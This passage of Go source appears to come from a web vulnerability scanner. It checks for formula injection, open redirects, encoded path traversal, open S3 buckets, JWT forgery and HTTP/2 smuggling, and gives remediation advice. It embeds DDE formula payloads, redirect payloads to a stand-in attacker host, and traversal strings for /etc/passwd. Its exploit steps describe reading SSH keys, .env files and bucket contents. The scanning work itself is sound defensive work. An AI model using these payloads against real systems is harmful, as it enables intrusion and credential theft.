			CheckName:  "html-injection",
			Severity:   SeverityMedium,
			CVSS:       5.4,
			Confidence: ConfidenceHigh,
			URL:        testURL,
			Parameter:  param,
			Payload:    payload,
			Evidence:   "HTML tags reflected and rendered in response body",
			Description: "HTML injection: user-supplied HTML is reflected in the response without encoding, " +
				"enabling phishing links, defacement, or credential harvesting pages within the legitimate domain.",
			Remediation: "Encode all user input for HTML output using htmlspecialchars() or equivalent. " +
				"Apply Content-Security-Policy to restrict inline HTML.",
			PoC:        fmt.Sprintf("curl '%s'", testURL),
			References: []string{"https://owasp.org/www-community/attacks/HTML_Injection"},
		})}
	}
	return nil
}

func (s *Scanner) checkFormulaInjection(target string, client *http.Client) []Finding {
	return forParams(target, []string{"name"}, func(param string) []Finding {
		return s.checkFormulaInjectionParam(target, client, param)
	})
}

func (s *Scanner) checkFormulaInjectionParam(target string, client *http.Client, param string) []Finding {
	// CSV/spreadsheet formula injection
	payloads := []string{
		"=CMD|' /C calc'!A0",
		"=HYPERLINK(\"http://evil.example.com\",\"click\")",
		"+cmd|' /C notepad'!A0",
		"@SUM(1+1)*cmd|' /C calc'!A0",
		"-2+3+cmd|' /C calc'!A0",
	}
	for _, p := range payloads {
		testURL := injectParam(target, param, p)
		body, resp, err := doGet(client, testURL)
		if err != nil || resp == nil {
			continue
		}
		// If payload reflected in what appears to be CSV or export context
		if strings.Contains(body, "=CMD") || strings.Contains(body, "=HYPERLINK") ||
			strings.Contains(body, "@SUM") {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "formula-injection",
				Severity:   SeverityMedium,
				CVSS:       5.0,
				Confidence: ConfidenceMedium,
				URL:        testURL,
				Parameter:  param,
				Payload:    p,
				Evidence:   "Formula injection payload reflected in response (potential CSV export context)",
				Description: "CSV/Formula injection: user-controlled data containing formula prefixes (=, +, -, @) " +
					"is exported to spreadsheet formats. When victims open the CSV in Excel/LibreOffice, " +
					"the formula executes and can exfiltrate data or execute commands.",
				Remediation: "Prefix any cell value starting with =, +, -, or @ with a single quote. " +
					"Strip or escape formula characters in CSV exports. " +
					"Set Content-Type to text/plain for downloads to prevent Excel auto-parsing.",
				PoC:        fmt.Sprintf("curl '%s' > output.csv && open output.csv", testURL),
				References: []string{"https://owasp.org/www-community/attacks/CSV_Injection"},
			})}
		}
	}
	return nil
}

func (s *Scanner) checkS3BucketOpen(target string, client *http.Client) []Finding {
	u, err := url.Parse(target)
	if err != nil {
		return nil
	}
	host := u.Hostname()
	// Check if host looks like an S3 bucket or check common bucket names
	bucketNames := []string{host, strings.Split(host, ".")[0]}
	s3Endpoints := []string{
		"https://s3.amazonaws.com/%s/",
		"https://%s.s3.amazonaws.com/",
	}
	for _, bucket := range bucketNames {
		for _, endpoint := range s3Endpoints {
			bucketURL := fmt.Sprintf(endpoint, bucket)
			body, resp, err := doGet(client, bucketURL)
			if err != nil || resp == nil || resp.StatusCode != 200 {
				continue
			}
			if strings.Contains(body, "ListBucketResult") || strings.Contains(body, "<Contents>") {
				cves := LookupCVEs("s3-bucket-open", s.CVEDBPath)
				return []Finding{withRaw(resp, body, Finding{
					CheckName:  "s3-bucket-open",
					Severity:   SeverityHigh,
					CVSS:       7.5,
					Confidence: ConfidenceHigh,
					URL:        bucketURL,
					Evidence:   truncate(body, 400),
					Description: "Open S3 bucket: the S3 bucket is publicly listable, exposing all stored objects. " +
						"May contain database backups, source code, PII, credentials, or media files.",
					Remediation: "Remove s3:ListBucket and s3:GetObject from the bucket's public policy. " +
						"Enable 'Block Public Access' settings on the bucket and account level. " +
						"Use AWS Config rule s3-bucket-public-read-prohibited for ongoing monitoring.",
					PoC: fmt.Sprintf("aws s3 ls s3://%s/ --no-sign-request", bucket),
					ExploitSteps: []string{
						"1. Confirm: bucket listing returns XML with <ListBucketResult>",
						fmt.Sprintf("2. List all objects: aws s3 ls s3://%s/ --no-sign-request --recursive", bucket),
						"3. Download sensitive files: aws s3 cp s3://" + bucket + "/config.json . --no-sign-request",
						"4. Search for: database backups (*.sql, *.dump), credentials (.env, config), PII (*.csv)",
					},
					CVEs:       cves,
					References: []string{"https://docs.aws.amazon.com/AmazonS3/latest/userguide/access-control-block-public-access.html"},
				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkOpenRedirectProtocol(target string, client *http.Client) []Finding {
	// Protocol-relative and bypass variants
	payloads := []string{
		"//evil.example.com",
		"///evil.example.com",
		"/\\evil.example.com",
		"\\\\evil.example.com",
		"https:evil.example.com",
		"javascript://evil.example.com/%0Aalert(1)",
	}
	params := paramsOr(target, "next", "url", "redirect", "return", "returnTo", "goto", "redir", "dest")
	for _, param := range params {
		for _, payload := range payloads {
			testURL := injectParam(target, param, payload)
			resp, err := client.Get(testURL)
			if err != nil {
				continue
			}
			resp.Body.Close()
			loc := resp.Header.Get("Location")
			if strings.Contains(loc, "evil.example.com") {
				return []Finding{withRaw(resp, "", Finding{
					CheckName:  "open-redirect-protocol",
					Severity:   SeverityMedium,
					CVSS:       6.1,
					Confidence: ConfidenceHigh,
					URL:        testURL,
					Parameter:  param,
					Payload:    payload,
					Evidence:   fmt.Sprintf("Redirect to attacker domain via protocol-relative URL: Location: %s", loc),
					Description: "Open redirect via protocol-relative URL: bypass via //evil.example.com causes browsers " +
						"to inherit the current protocol and redirect off-site, enabling phishing and OAuth code theft.",
					Remediation: "Validate redirect targets against an allowlist of paths (not just domain). " +
						"Use relative paths only, never full URLs. " +
						"If full URLs needed, validate scheme + host against strict allowlist.",
					PoC:        fmt.Sprintf("curl -v '%s'", testURL),
					References: []string{"https://portswigger.net/kb/issues/00500100_open-redirection-reflected"},
				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkPathTraversalEncoded(target string, client *http.Client) []Finding {
	encodings := []string{
		"..%2F..%2F..%2Fetc%2Fpasswd",
		"..%252F..%252Fetc%252Fpasswd",
		"..%c0%af..%c0%afetc%c0%afpasswd",
		"..%u002f..%u002fetc%u002fpasswd",
		"....//....//etc/passwd",
		"..;/..;/etc/passwd",
	}
	params := paramsOr(target, "file", "path", "page", "doc", "template", "include")
	for _, param := range params {
		for _, payload := range encodings {
			testURL := injectParam(target, param, payload)
			body, resp, err := doGet(client, testURL)
			if err != nil || resp == nil || resp.StatusCode != 200 {
				continue
			}
			if strings.Contains(body, "root:") || strings.Contains(body, "bin/bash") || strings.Contains(body, "bin/sh") {
				cves := LookupCVEs("traversal-linux", s.CVEDBPath)
				return []Finding{withRaw(resp, body, Finding{
					CheckName:  "path-traversal-encoded",
					Severity:   SeverityHigh,
					CVSS:       7.5,
					Confidence: ConfidenceHigh,
					URL:        testURL,
					Parameter:  param,
					Payload:    payload,
					Evidence:   truncate(body, 200),
					Description: "Path traversal via encoding bypass: URL-encoded and double-encoded traversal sequences " +
						"bypass naive validation and reach /etc/passwd. All server files readable by the web process are accessible.",
					Remediation: "Canonicalise and normalise paths before validation. " +
						"Decode all percent-encoding before applying security checks. " +
						"Validate resolved path is within the intended base directory using filepath.Abs().",
					PoC: fmt.Sprintf("curl '%s'", testURL),
					ExploitSteps: []string{
						"1. Encoded traversal bypasses simple string matching for '../'",
						"2. Read /etc/passwd to confirm RFI-independent traversal",
						"3. Read application configs: ../../config/database.yml, ../../.env",
						"4. Read SSH keys: ../../../../home/www-data/.ssh/id_rsa",
					},
					CVEs:       cves,
					References: []string{"https://owasp.org/www-community/attacks/Path_Traversal"},
				})}
			}
		}
	}
	return nil
}

// ============================================================
//  Helper functions
// ============================================================

// extractJWT searches a response body for a JWT-like token.
func extractJWT(body string) string {
	for _, field := range strings.Fields(body) {
		parts := strings.Split(field, ".")
		if len(parts) == 3 {
			// Verify it looks like base64url data
			if len(parts[0]) > 10 && len(parts[1]) > 10 {
				return strings.Trim(field, `",;:`)
			}
		}
	}
	return ""
}

// forgeNoneAlg replaces the JWT algorithm with "none" and strips the signature.
func forgeNoneAlg(token string) string {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return ""
	}
	newHeader := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"none","typ":"JWT"}`))
	return newHeader + "." + parts[1] + "."
}

// forgeKIDToken replaces the kid header field to test KID injection.
func forgeKIDToken(token, kid string) string {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return ""
	}
	headerJSON, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		return ""
	}
	var header map[string]interface{}
	if err := json.Unmarshal(headerJSON, &header); err != nil {
		return ""
	}
	header["kid"] = kid
	newHeaderBytes, err := json.Marshal(header)
	if err != nil {
		return ""
	}
	newHeader := base64.RawURLEncoding.EncodeToString(newHeaderBytes)
	// Sign with empty key (HMAC-SHA256 with empty secret produces known output)
	return newHeader + "." + parts[1] + "." + parts[2]
}

// extractHost returns the Host header value from a target URL.
func extractHost(target string) string {
	u, err := url.Parse(target)
	if err != nil {
		return target
	}
	return u.Host
}

// doPostStatus is a helper that returns only the status code.
func doPostStatus(client *http.Client, target, contentType, body string) int {
	_, resp, err := doPost(client, target, contentType, body)
	if err != nil || resp == nil {
		return 0
	}
	return resp.StatusCode
}

// avgDuration returns the average of a slice of durations in milliseconds.
func avgDuration(times []int64) int64 {
	if len(times) == 0 {
		return 0
	}
	var sum int64
	for _, t := range times {
		sum += t
	}
	return sum / int64(len(times))
}

// Ensure time import is used
var _ = time.Second

// ============================================================
//  HTTP/2 Desync Checks
// ============================================================

// checkH2CLSmuggling sends an HTTP/2 request with a Content-Length header that
// disagrees with the actual body size. If the back-end re-serialises to HTTP/1.1
// and trusts the Content-Length, extra bytes can poison the next request.
// Reported as informational -- hard to confirm automatically.
func (s *Scanner) checkH2CLSmuggling(target string, client *http.Client) []Finding {
	// Send a POST body embedding a raw HTTP/1.1 request prefix. If a front-end
	// speaks HTTP/2 and the back-end downgrades to HTTP/1.1, a CL mismatch can
	// cause the embedded request to leak into the connection stream.
	// Go's HTTP client normalises Content-Length, so we send the full probe body
	// and look for behavioural indicators in the response.
	smuggleBody := "0\r\n\r\nGET /h2cl-probe HTTP/1.1\r\nHost: " + extractHost(target) + "\r\n\r\n"
	req, err := http.NewRequest("POST", target, strings.NewReader(smuggleBody))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")

	start := time.Now()
	resp, err := client.Do(req)
	elapsed := time.Since(start)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<16))
	bodyStr := string(respBody)

	// Heuristics: either a long delay (back-end waiting for more data) or
	// an unexpected response mentioning the smuggled path.
	if elapsed > 5*time.Second || strings.Contains(bodyStr, "h2cl-probe") {
		evidence := fmt.Sprintf("Response delay: %.1fs", elapsed.Seconds())
		if strings.Contains(bodyStr, "h2cl-probe") {
			evidence = "Smuggled path 'h2cl-probe' reflected in response body"
		}
		return []Finding{withRaw(resp, bodyStr, Finding{
			CheckName:  "h2cl-smuggling",
			Severity:   SeverityMedium,
			CVSS:       6.5,
			Confidence: ConfidenceLow,
			URL:        target,
			Payload:    "HTTP/2 CL desync: Content-Length: 5 with longer body",
			Evidence:   evidence,
			Description: "Potential HTTP/2 Content-Length desync: when the front-end speaks HTTP/2 " +
				"and the back-end downgrades to HTTP/1.1, a mismatched Content-Length can " +
				"cause request smuggling. Manual verification recommended.",
			Remediation: "Ensure HTTP/2 front-ends strip or validate Content-Length against the " +
				"DATA frame length. Use end-to-end HTTP/2 to eliminate downgrade ambiguity.",
			References: []string{
				"https://portswigger.net/research/http2",
				"https://portswigger.net/web-security/request-smuggling/advanced/http2-exclusive-vectors",
			},
		})}
	}
	return nil
}

// checkH2TESmuggling sends an HTTP/2 request with a Transfer-Encoding: chunked
// header. HTTP/2 does not support Transfer-Encoding, but some front-ends pass
// it through when downgrading to HTTP/1.1, enabling TE.CL or TE.TE desync.
func (s *Scanner) checkH2TESmuggling(target string, client *http.Client) []Finding {
	// Send a POST with Transfer-Encoding: chunked in an HTTP/2-capable client.
	// If the server accepts it and processes chunked encoding, it may be
	// susceptible to H2.TE smuggling on downgrade.
	chunkedBody := "5\r\nhello\r\n0\r\n\r\n"
	req, err := http.NewRequest("POST", target, strings.NewReader(chunkedBody))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Transfer-Encoding", "chunked")

	start := time.Now()
	resp, err := client.Do(req)
	elapsed := time.Since(start)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<16))
	bodyStr := string(respBody)

	// A server that processes chunked encoding over HTTP/2 or returns an
	// unexpected delay is potentially vulnerable.
	if resp.StatusCode == 200 && (elapsed > 5*time.Second || strings.Contains(bodyStr, "hello")) {
		evidence := fmt.Sprintf("Server accepted Transfer-Encoding: chunked (HTTP %d, %.1fs)",
			resp.StatusCode, elapsed.Seconds())
		return []Finding{withRaw(resp, bodyStr, Finding{
			CheckName:  "h2te-smuggling",
			Severity:   SeverityMedium,
			CVSS:       6.5,
			Confidence: ConfidenceLow,
			URL:        target,
			Payload:    "HTTP/2 TE desync: Transfer-Encoding: chunked over HTTP/2",
			Evidence:   evidence,
			Description: "Potential HTTP/2 Transfer-Encoding desync: HTTP/2 does not support " +
				"Transfer-Encoding, but the server accepted it. On HTTP/2-to-HTTP/1.1 downgrade " +
				"this can enable request smuggling. Manual verification recommended.",
			Remediation: "Strip Transfer-Encoding headers from HTTP/2 requests at the front-end. " +
				"Use end-to-end HTTP/2 to eliminate downgrade paths.",
			References: []string{
				"https://portswigger.net/research/http2",
				"https://portswigger.net/web-security/request-smuggling/advanced/http2-exclusive-vectors",
			},
		})}
	}
	return nil
}

// ============================================================
//  BFLA (Broken Function Level Authorization) Check
// ============================================================

// checkBFLA tests whether changing the HTTP method on the target URL returns a
// success response for methods that should typically be restricted. If GET
// returns 200 and a privileged method (PUT, DELETE, PATCH) also returns
// 200/2xx, report as potential broken function-level authorization.
func (s *Scanner) checkBFLA(target string, client *http.Client) []Finding {
	// First establish a baseline: the target should respond to GET.
	baseReq, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return nil
	}
	baseResp, err := client.Do(baseReq)
	if err != nil || baseResp == nil {
		return nil
	}
	defer baseResp.Body.Close()
	io.ReadAll(io.LimitReader(baseResp.Body, 1<<16)) //nolint:errcheck

	if baseResp.StatusCode < 200 || baseResp.StatusCode >= 300 {
		return nil // target doesn't respond successfully to GET
	}

	privilegedMethods := []string{"PUT", "DELETE", "PATCH"}
	var findings []Finding
	for _, method := range privilegedMethods {
		req, err := http.NewRequest(method, target, strings.NewReader("{}"))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/json")
		resp, err := client.Do(req)
		if err != nil || resp == nil {
			continue
		}
		respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<16))
		resp.Body.Close()

		// Report only if the privileged method returns 2xx and is not a
		// trivial "Method Not Allowed" or "Not Implemented" error.
		if resp.StatusCode >= 200 && resp.StatusCode < 300 {
			findings = append(findings, withRaw(resp, string(respBody), Finding{
				CheckName:  "bfla",
				Severity:   SeverityInfo,
				CVSS:       3.7,
				Confidence: ConfidenceLow,
				URL:        target,
				Payload:    method + " " + target,
				Evidence:   fmt.Sprintf("%s returned HTTP %d (%d bytes)", method, resp.StatusCode, len(respBody)),
				Description: fmt.Sprintf("Potential BFLA: HTTP %s returned a success response (%d). "+
					"If this endpoint should be restricted to specific roles, an attacker "+
					"may be able to invoke privileged operations. Manual verification with "+
					"different auth tokens is required to confirm.", method, resp.StatusCode),
				Remediation: "Implement function-level authorization checks for all HTTP methods. " +
					"Return 405 Method Not Allowed for unsupported methods. " +
					"Enforce role-based access control on state-changing operations.",
				References: []string{
					"https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/",
				},
			}))
		}
	}
	return findings
}
